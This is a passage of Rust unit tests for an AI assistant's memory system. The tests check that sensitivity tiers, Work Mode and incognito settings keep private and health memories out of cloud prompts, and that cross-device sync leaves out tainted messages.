                "health.peanut",
                Some(MemorySensitivityTier::L2SensitivePrivate),
                "user",
                0.95,
                0.95,
            )
            .unwrap()
            .unwrap();

        // Work Mode ON: query touching work + coffee + peanut
        // L1 & L2 MUST be blocked AND their access_count MUST remain strictly 0!
        let (work_block, _) = mgr
            .recall_for_destination(
                "Rust SQLite WAL coffee latte 花生 过敏",
                6,
                MemoryEgressDestination::CloudLlm,
                true,
            )
            .unwrap();
        assert!(work_block.included_ids.contains(&l0_work.id));
        assert!(!work_block.included_ids.contains(&l1_personal.id));
        assert!(!work_block.included_ids.contains(&l2_health.id));
        assert!(work_block.blocked_count >= 1);

        assert_eq!(
            mgr.db()
                .get_memory_by_id(&l0_work.id)
                .unwrap()
                .unwrap()
                .access_count,
            1
        );
        assert_eq!(
            mgr.db()
                .get_memory_by_id(&l1_personal.id)
                .unwrap()
                .unwrap()
                .access_count,
            0,
            "Blocked Work-Mode L1 item MUST NOT have access_count incremented!"
        );
        assert_eq!(
            mgr.db()
                .get_memory_by_id(&l2_health.id)
                .unwrap()
                .unwrap()
                .access_count,
            0,
            "Blocked Work-Mode L2 item MUST NOT have access_count incremented!"
        );

        // Suppressed touch (incognito/tainted) MUST NOT touch even allowed items!
        let (suppressed_block, _) = mgr
            .recall_for_destination_with_options(
                "今晚聚餐点什么菜，注意花生过敏",
                6,
                MemoryEgressDestination::CloudLlm,
                false,
                DEFAULT_EVIDENCE_TOKEN_BUDGET,
                DEFAULT_MAX_EVIDENCE_REFS,
                true,
            )
            .unwrap();
        assert!(suppressed_block.included_ids.contains(&l2_health.id));
        assert_eq!(
            mgr.db()
                .get_memory_by_id(&l2_health.id)
                .unwrap()
                .unwrap()
                .access_count,
            0,
            "Suppressed incognito/tainted recall MUST NOT increment access_count!"
        );
    }

    #[test]
    fn v9_standalone_greeting_bypass_zero_hits_and_zero_access_touches() {
        let mgr = make_manager();
        let mem = mgr
            .add_or_evolve_memory(
                "你好 hello thanks okay 晚安 早安 拜拜 好的",
                "fact",
                "semantic",
                "greet.test",
                Some(MemorySensitivityTier::L0General),
                "user",
                0.9,
                0.9,
            )
            .unwrap()
            .unwrap();

        for g in [
            "hi",
            "hello!",
            "hey",
            "thanks",
            "thank you.",
            "ok",
            "okay~",
            "你好",
            "你好！",
            "谢谢",
            "好的",
            "嗯",
            "晚安",
            "早安",
            "拜拜",
        ] {
            assert!(
                is_standalone_trivial_turn(g),
                "Expected '{g}' to trigger standalone greeting bypass"
            );
            let (blk, tel) = mgr
                .recall_for_destination(g, 6, MemoryEgressDestination::CloudLlm, false)
                .unwrap();
            assert!(
                blk.prompt_text.is_empty(),
                "Greeting '{g}' must emit empty prompt"
            );
            assert!(blk.included_ids.is_empty());
            assert_eq!(tel.vector_hits, 0);
            assert_eq!(tel.fts_hits, 0);
            assert_eq!(tel.tripartite_hits, 0);
        }

        // Non-greetings MUST NOT bypass
        for non_g in [
            "/incognito on",
            "ok?",
            "你好，今晚聚餐吃什么？",
            "hi, remember my peanut allergy",
            "hello world this is a longer request",
        ] {
            assert!(
                !is_standalone_trivial_turn(non_g),
                "Expected '{non_g}' NOT to trigger standalone greeting bypass"
            );
        }

        assert_eq!(
            mgr.db()
                .get_memory_by_id(&mem.id)
                .unwrap()
                .unwrap()
                .access_count,
            0,
            "Bypassed greetings must perform 0 access touches"
        );
    }

    #[test]
    fn v9_paired_eval_lexical_mmr_diversity_token_budget_and_polarity_date_preservation() {
        // Duplicate-heavy memory pool: 5 near-duplicate Rust paraphrases + distinct constraints,
        // opposite-polarity pair, and distinct-date pair
        let mk = |id: &str, text: &str, polarity: i32, tier: &str, enc: bool| CanonicalMemoryItem {
            id: id.into(),
            category: "fact".into(),
            content: if enc {
                ENCRYPTED_DISK_PLACEHOLDER.into()
            } else {
                text.into()
            },
            search_summary: if enc { text.into() } else { String::new() },
            polarity,
            sensitivity_tier: tier.into(),
            is_encrypted: enc,
            scope_tags: r#"["work"]"#.into(),
            ..Default::default()
        };

        let items = vec![
            mk(
                "dup-1",
                "Project uses Rust Cargo workspace with SQLite WAL mode",
                1,
                "L0",
                false,
            ),
            mk(
                "dup-2",
                "Project uses Rust Cargo workspace and SQLite WAL mode",
                1,
                "L0",
                false,
            ),
            mk(
                "dup-3",
                "Project uses Rust Cargo workspace with SQLite WAL",
                1,
                "L0",
                false,
            ),
            mk(
                "dup-4",
                "Project uses Rust workspace with SQLite WAL mode",
                1,
                "L0",
                false,
            ),
            mk(
                "dup-5",
                "Project uses Rust Cargo workspace SQLite WAL mode",
                1,
                "L0",
                false,
            ),
            mk("pol-pos", "团队聚餐喜欢吃火锅底料清淡口味", 1, "L1", false),
            mk("pol-neg", "团队聚餐不吃火锅香菜和麻辣口味", -1, "L1", false),
            mk(
                "date-1",
                "Release freeze deadline scheduled on 2026-05-01 for v9",
                1,
                "L0",
                false,
            ),
            mk(
                "date-2",
                "Release freeze deadline scheduled on 2026-05-15 for v10",
                1,
                "L0",
                false,
            ),
            mk("l2-1", "[health] allergic to peanut", 1, "L2", true),
            mk(
                "sched-1",
                "Morning deep work focus window runs from 09:00 to 11:30",
                1,
                "L1",
                false,
            ),
        ];
        let scored: Vec<(&CanonicalMemoryItem, f64)> = vec![
            (&items[0], 1.00_f64),
            (&items[1], 0.98_f64),
            (&items[2], 0.96_f64),
            (&items[3], 0.94_f64),
            (&items[4], 0.92_f64),
            (&items[5], 0.85_f64),
            (&items[6], 0.84_f64),
            (&items[7], 0.82_f64),
            (&items[8], 0.81_f64),
            (&items[9], 0.78_f64),
            (&items[10], 0.76_f64),
        ];

        let group_of = |id: &str| -> &'static str {
            if id.starts_with("dup-") {
                "rust_wal"
            } else if id == "pol-pos" {
                "hotpot_pos"
            } else if id == "pol-neg" {
                "hotpot_neg"
            } else if id == "date-1" {
                "date_may01"
            } else if id == "date-2" {
                "date_may15"
            } else if id == "l2-1" {
                "allergy"
            } else {
                "schedule"
            }
        };

        // Baseline top-6 by relevance only picks 5 Rust duplicates + 1 hotpot -> 2/6 distinct constraints!
        let baseline_groups: std::collections::HashSet<&str> = scored
            .iter()
            .take(6)
            .map(|(m, _)| group_of(&m.id))
            .collect();
        // V9 lexical MMR (λ = 0.72) breaks paraphrase crowding AND keeps opposite-polarity & distinct dates!
        let mmr_top6 = select_memories_mmr(&scored, 6, MEMORY_MMR_LAMBDA);
        let mmr_groups: std::collections::HashSet<&str> =
            mmr_top6.iter().map(|m| group_of(&m.id)).collect();

        let base_cov = baseline_groups.len() as f64 / 6.0_f64;
        let mmr_cov = mmr_groups.len() as f64 / 6.0_f64;
        assert!(
            mmr_cov - base_cov >= 0.10_f64,
            "Expected >=+10pp distinct constraint coverage gain at K=6, got baseline={base_cov:.2}, mmr={mmr_cov:.2}"
        );
        // Opposite-polarity pair BOTH survive MMR!
        assert!(mmr_top6.iter().any(|m| m.id == "pol-pos"));
        assert!(mmr_top6.iter().any(|m| m.id == "pol-neg"));
        // Distinct-date pair BOTH survive MMR!
        assert!(mmr_top6.iter().any(|m| m.id == "date-1"));
        assert!(mmr_top6.iter().any(|m| m.id == "date-2"));

        // Cluttered-turn token budget & unsolicited `general` scene wildcard drop:
        let verbose_items: Vec<CanonicalMemoryItem> = (0..10)
            .map(|i| CanonicalMemoryItem {
                id: format!("verbose-{i}"),
                category: "work".into(),
                content: format!(
                    "Detailed architecture note {i}: {}",
                    "Rust WAL SQLite concurrent reader pool and deterministic testing. ".repeat(6)
                ),
                sensitivity_tier: "L0".into(),
                scope_tags: r#"["work"]"#.into(),
                ..Default::default()
            })
            .collect();
        let general_wildcard_scene = aemeath_core::MemorySceneRecord {
            scene_key: "general_profile".into(),
            title: "general profile".into(),
            scope_tag: "general".into(),
            max_sensitivity_tier: "L0".into(),
            summary_markdown: "- Unsolicited general wildcard line that must be dropped".into(),
            source_memory_ids_json: r#"["g1"]"#.into(),
            updated_at_utc: chrono::Utc::now().to_rfc3339(),
        };

        // Naive unbounded baseline tokens (all 10 items + general scene dump)
        let naive_dump = format!(
            "{}\n### Scene: {}\n{}",
            verbose_items
                .iter()
                .map(|m| format!("- [L0|work] {}", m.content))
                .collect::<Vec<_>>()
                .join("\n"),
            general_wildcard_scene.title,
            general_wildcard_scene.summary_markdown
        );
        let naive_tokens = aemeath_core::estimate_tokens(&naive_dump);

        let work_scopes = vec!["work".to_string()];
        let normal_block = ContextualIntegrityGate::format_for_destination_with_budget(
            &verbose_items,
            MemoryEgressDestination::CloudLlm,
            None,
            Some(&work_scopes),
            false,
            std::slice::from_ref(&general_wildcard_scene),
            DEFAULT_EVIDENCE_TOKEN_BUDGET,
            DEFAULT_MAX_EVIDENCE_REFS,
        );
        let normal_tokens = aemeath_core::estimate_tokens(&normal_block.prompt_text);
        assert!(
            normal_tokens <= DEFAULT_EVIDENCE_TOKEN_BUDGET,
            "Normal evidence block must stay <=600 tokens, got {normal_tokens}"
        );
        assert!(normal_block.included_ids.len() <= DEFAULT_MAX_EVIDENCE_REFS);
        assert!(
            !normal_block
                .prompt_text
                .contains("Unsolicited general wildcard"),
            "Unsolicited `general` scene wildcard must be dropped!"
        );
        let reduction = 1.0_f64 - (normal_tokens as f64 / naive_tokens.max(1) as f64);
        assert!(
            reduction >= 0.25_f64,
            "Expected >=25% token reduction on cluttered turns, got {:.1}% ({naive_tokens} -> {normal_tokens})",
            reduction * 100.0_f64
        );

        // Tight budget (<=384 tokens)
        let tight_block = ContextualIntegrityGate::format_for_destination_with_budget(
            &verbose_items,
            MemoryEgressDestination::CloudLlm,
            None,
            Some(&work_scopes),
            false,
            &[general_wildcard_scene],
            TIGHT_EVIDENCE_TOKEN_BUDGET,
            DEFAULT_MAX_EVIDENCE_REFS,
        );
        let tight_tokens = aemeath_core::estimate_tokens(&tight_block.prompt_text);
        assert!(
            tight_tokens <= TIGHT_EVIDENCE_TOKEN_BUDGET,
            "Tight evidence block must stay <=384 tokens, got {tight_tokens}"
        );
    }

    #[test]
    fn v9_live_scene_member_resolution_ignores_stale_prose_and_fixed_clock_idempotency() {
        let mgr = make_manager();
        let m1 = mgr
            .add_or_evolve_memory(
                "Work project uses Rust workspace with WAL mode",
                "work",
                "semantic",
                "work.arch",
                Some(MemorySensitivityTier::L0General),
                "user",
                0.95,
                0.95,
            )
            .unwrap()
            .unwrap();
        let m2 = mgr
            .add_or_evolve_memory(
                "Deployment target requires Windows MSVC release build",
                "work",
                "semantic",
                "work.deploy",
                Some(MemorySensitivityTier::L0General),
                "user",
                0.90,
                0.85,
            )
            .unwrap()
            .unwrap();

        let fixed_now = chrono::DateTime::parse_from_rfc3339("2026-12-07T09:00:00Z")
            .unwrap()
            .with_timezone(&chrono::Utc);
        let cons = MemoryConsolidationService::new(mgr.clone());
        let rep1 = cons.run_consolidation_at(fixed_now).unwrap();
        assert!(rep1.scenes_rebuilt >= 1);

        // Second fixed-clock consolidation MUST produce 0 scene mutations & 0 link mutations!
        let rep2 = cons.run_consolidation_at(fixed_now).unwrap();
        assert_eq!(
            rep2.scenes_rebuilt, 0,
            "Fixed-clock double consolidation must mutate 0 scenes"
        );
        assert_eq!(
            rep2.links_created, 0,
            "Fixed-clock double consolidation must create 0 duplicate links"
        );

        // Tamper stored scene `summary_markdown` with fake stale prose; production recall MUST ignore it
        // and instead resolve `source_memory_ids_json` LIVE through ContextualIntegrityGate!
        let mut sc = mgr
            .db()
            .list_memory_scenes()
            .unwrap()
            .into_iter()
            .find(|s| s.scene_key == "work_and_engineering")
            .unwrap();
        sc.summary_markdown = "- STALE_CACHED_PROSE_NEVER_EMIT".into();
        mgr.db().upsert_memory_scene(&sc).unwrap();

        let (blk, _) = mgr
            .recall_for_destination(
                "Rust workspace work architecture",
                2,
                MemoryEgressDestination::CloudLlm,
                true,
            )
            .unwrap();
        assert!(!blk.prompt_text.contains("STALE_CACHED_PROSE_NEVER_EMIT"));
        assert!(blk.included_ids.contains(&m1.id));
        assert!(
            blk.included_ids.contains(&m2.id),
            "Matched work scene should live-resolve sibling member m2 from source_memory_ids_json"
        );

        // Escalate m2 from L0 -> L2 (private) -> Work Mode live resolution IMMEDIATELY revokes m2!
        let mut esc = mgr.db().get_memory_by_id(&m2.id).unwrap().unwrap();
        esc.sensitivity_tier = "L2".into();
        esc.is_encrypted = true;
        esc.content = ENCRYPTED_DISK_PLACEHOLDER.into();
        esc.search_summary = "[work] private deployment token".into();
        mgr.db().upsert_memory_item(&esc).unwrap();

        let (work_after_esc, _) = mgr
            .recall_for_destination(
                "Rust workspace work architecture",
                2,
                MemoryEgressDestination::CloudLlm,
                true,
            )
            .unwrap();
        assert!(!work_after_esc.included_ids.contains(&m2.id));
        assert!(!work_after_esc
            .prompt_text
            .contains("private deployment token"));
    }

    #[test]
    fn v9_strict_consolidation_merge_guards_and_hardened_1hop_no_l2_traversal() {
        let mgr = make_manager();
        let now = chrono::Utc::now().to_rfc3339();

        // Pairs that MUST NOT merge during consolidation:
        // 1. Mismatched sensitivity_tier (L0 vs L1)
        mgr.db()
            .upsert_memory_item(&CanonicalMemoryItem {
                id: "guard-tier-l0".into(),
                content: "Prefer structured markdown bullet output format".into(),
                sensitivity_tier: "L0".into(),
                scope_tags: r#"["work"]"#.into(),
                created_at_utc: now.clone(),
                updated_at_utc: now.clone(),
                valid_from_utc: now.clone(),
                ..Default::default()
            })
            .unwrap();
        mgr.db()
            .upsert_memory_item(&CanonicalMemoryItem {
                id: "guard-tier-l1".into(),
                content: "Prefer structured markdown bullet output format".into(),
                sensitivity_tier: "L1".into(),
                scope_tags: r#"["work"]"#.into(),
                created_at_utc: now.clone(),
                updated_at_utc: now.clone(),
                valid_from_utc: now.clone(),
                ..Default::default()
            })
            .unwrap();

        // 2. Mismatched scope_tags (work vs hobby)
        mgr.db()
            .upsert_memory_item(&CanonicalMemoryItem {
                id: "guard-scope-a".into(),
                content: "Keep daily review sessions under twenty minutes".into(),
                sensitivity_tier: "L0".into(),
                scope_tags: r#"["work"]"#.into(),
                created_at_utc: now.clone(),
                updated_at_utc: now.clone(),
                valid_from_utc: now.clone(),
                ..Default::default()
            })
            .unwrap();
        mgr.db()
            .upsert_memory_item(&CanonicalMemoryItem {
                id: "guard-scope-b".into(),
                content: "Keep daily review sessions under twenty minutes".into(),
                sensitivity_tier: "L0".into(),
                scope_tags: r#"["hobby"]"#.into(),
                created_at_utc: now.clone(),
                updated_at_utc: now.clone(),
                valid_from_utc: now.clone(),
                ..Default::default()
            })
            .unwrap();

        // 3. Double-pinned rows
        mgr.db()
            .upsert_memory_item(&CanonicalMemoryItem {
                id: "guard-pin-1".into(),
                content: "Always run clippy with deny warnings before shipping".into(),
                sensitivity_tier: "L0".into(),
                scope_tags: r#"["work"]"#.into(),
                is_pinned: true,
                created_at_utc: now.clone(),
                updated_at_utc: now.clone(),
                valid_from_utc: now.clone(),
                ..Default::default()
            })
            .unwrap();
        mgr.db()
            .upsert_memory_item(&CanonicalMemoryItem {
                id: "guard-pin-2".into(),
                content: "Always run clippy with deny warnings before shipping".into(),
                sensitivity_tier: "L0".into(),
                scope_tags: r#"["work"]"#.into(),
                is_pinned: true,
                created_at_utc: now.clone(),
                updated_at_utc: now.clone(),
                valid_from_utc: now.clone(),
                ..Default::default()
            })
            .unwrap();

        let cons = MemoryConsolidationService::new(mgr.clone());
        let rep = cons.run_consolidation().unwrap();
        assert_eq!(
            rep.duplicates_merged, 0,
            "Strict merge guards must prevent merging mismatched tier/scope/double-pinned rows"
        );

        // Hardened 1-hop associative expansion: MUST check explicit `related_entity` AND NEVER traverse L2 nodes!
        let l2_node = mgr
            .add_or_evolve_memory(
                "我叫林晓明，对花生过敏，住在朝阳区建国路88号",
                "health",
                "belief",
                "health.l2node",
                Some(MemorySensitivityTier::L2SensitivePrivate),
                "user",
                0.95,
                0.95,
            )
            .unwrap()
            .unwrap();
        let l0_nonrel = mgr
            .add_or_evolve_memory(
                "Non-related_entity linked target node",
                "work",
                "semantic",
                "work.nonrel",
                Some(MemorySensitivityTier::L0General),
                "user",
                0.9,
                0.8,
            )
            .unwrap()
            .unwrap();
        mgr.db()
            .upsert_memory_link(&aemeath_core::MemoryLink {
                id: "lnk-to-l2".into(),
                source_memory_id: "guard-tier-l0".into(),
                target_memory_id: l2_node.id.clone(),
                relation_type: "related_entity".into(),
                weight: 0.99,
                created_at_utc: now.clone(),
            })
            .unwrap();
        mgr.db()
            .upsert_memory_link(&aemeath_core::MemoryLink {
                id: "lnk-custom-rel".into(),
                source_memory_id: "guard-tier-l0".into(),
                target_memory_id: l0_nonrel.id.clone(),
                relation_type: "custom_bridge".into(),
                weight: 0.99,
                created_at_utc: now,
            })
            .unwrap();

        let links = mgr
            .db()
            .list_semantic_links_with_degree("guard-tier-l0")
            .unwrap();
        assert!(
            links.iter().all(|(id, _, _)| id != &l2_node.id),
            "1-hop associative links MUST NEVER traverse L2 nodes!"
        );
        assert!(
            links.iter().all(|(id, _, _)| id != &l0_nonrel.id),
            "1-hop associative links MUST require explicit `related_entity` relation!"
        );
    }

    #[test]
    fn v9_wire_v2_sync_excludes_tainted_messages_keeps_wire_unchanged_and_stamps_null_on_import() {
        let sync_dir = tempdir().unwrap();
        let pass = "v9-wire-v2-taint-sync-pass";
        let mgr_a = make_manager();
        let mgr_b = make_manager();
        let db_a = mgr_a.db();
        let db_b = mgr_b.db();

        db_a.upsert_thread(&aemeath_core::ConversationThread {
            id: "th-v9-sync".into(),
            title: "V9 Sync Thread".into(),
            is_pinned: false,
            is_incognito: false,
            created_at_utc: "2026-12-07T08:00:00Z".into(),
            updated_at_utc: "2026-12-07T08:05:00Z".into(),
        })
        .unwrap();

        // Clean (0), Legacy (NULL), and Tainted (1) messages on Device A
        db_a.append_message(&aemeath_core::ConversationMessage {
            id: "msg-clean".into(),
            thread_id: "th-v9-sync".into(),
            role: "assistant".into(),
            content: "Clean attested reply".into(),
            llm_safe_content: "Clean attested reply".into(),
            is_incognito: false,
            evidence_tainted: Some(false),
            provider_label: "Local".into(),
            latency_ms: 10,
            citations_json: "[]".into(),
            created_at_utc: "2026-12-07T08:01:00Z".into(),
        })
        .unwrap();
        db_a.append_message(&aemeath_core::ConversationMessage {
            id: "msg-legacy-null".into(),
            thread_id: "th-v9-sync".into(),
            role: "assistant".into(),
            content: "Legacy v10 reply".into(),
            llm_safe_content: "Legacy v10 reply".into(),
            is_incognito: false,
            evidence_tainted: None,
            provider_label: "Local".into(),
            latency_ms: 12,
            citations_json: "[]".into(),
            created_at_utc: "2026-12-07T08:02:00Z".into(),
        })
        .unwrap();
        db_a.append_message(&aemeath_core::ConversationMessage {
            id: "msg-tainted".into(),
            thread_id: "th-v9-sync".into(),
            role: "assistant".into(),
            content: "Tainted RAG/web reply NEVER exported".into(),
            llm_safe_content: "Tainted RAG/web reply NEVER exported".into(),
            is_incognito: false,
            evidence_tainted: Some(true),
            provider_label: "Cloud".into(),
            latency_ms: 25,
            citations_json: "[]".into(),
            created_at_utc: "2026-12-07T08:03:00Z".into(),
        })
        .unwrap();

        let rep_a = CrossDeviceSyncService::new(mgr_a.clone())
            .sync_now(sync_dir.path(), "dev-v9-a", Some(pass))
            .unwrap();
        assert_eq!(
            rep_a.exported_messages, 2,
            "Wire v2 export MUST include clean (0) & legacy (NULL) and EXCLUDE tainted (1)!"
        );

        // Verify outer Wire v2 envelope stays schemaVersion=2 and carries zero evidence_tainted field
        let raw_line =
            std::fs::read_to_string(sync_dir.path().join("devices").join("dev-v9-a.jsonl"))
                .unwrap();
        let env_json: serde_json::Value = serde_json::from_str(raw_line.trim()).unwrap();
        assert_eq!(env_json["schemaVersion"], 2);
        assert!(!raw_line.contains("evidenceTainted"));
        assert!(!raw_line.contains("evidence_tainted"));

        // Import onto Device B
        let rep_b = CrossDeviceSyncService::new(mgr_b.clone())
            .sync_now(sync_dir.path(), "dev-v9-b", Some(pass))
            .unwrap();
        assert_eq!(rep_b.imported_messages, 2);

        let msgs_b = db_b.list_messages("th-v9-sync").unwrap();
        assert_eq!(msgs_b.len(), 2);
        assert!(msgs_b.iter().any(|m| m.id == "msg-clean"));
        assert!(msgs_b.iter().any(|m| m.id == "msg-legacy-null"));
        assert!(
            msgs_b.iter().all(|m| m.id != "msg-tainted"),
            "Tainted message MUST NOT reach peer device!"
        );
        // Fail-closed: ALL imported peer messages MUST be stamped evidence_tainted = NULL!
        for m in &msgs_b {
            assert_eq!(
                m.evidence_tainted, None,
                "Imported peer message '{}' MUST have evidence_tainted = NULL (unknown/fail-closed)",
                m.id
            );
        }
    }
}
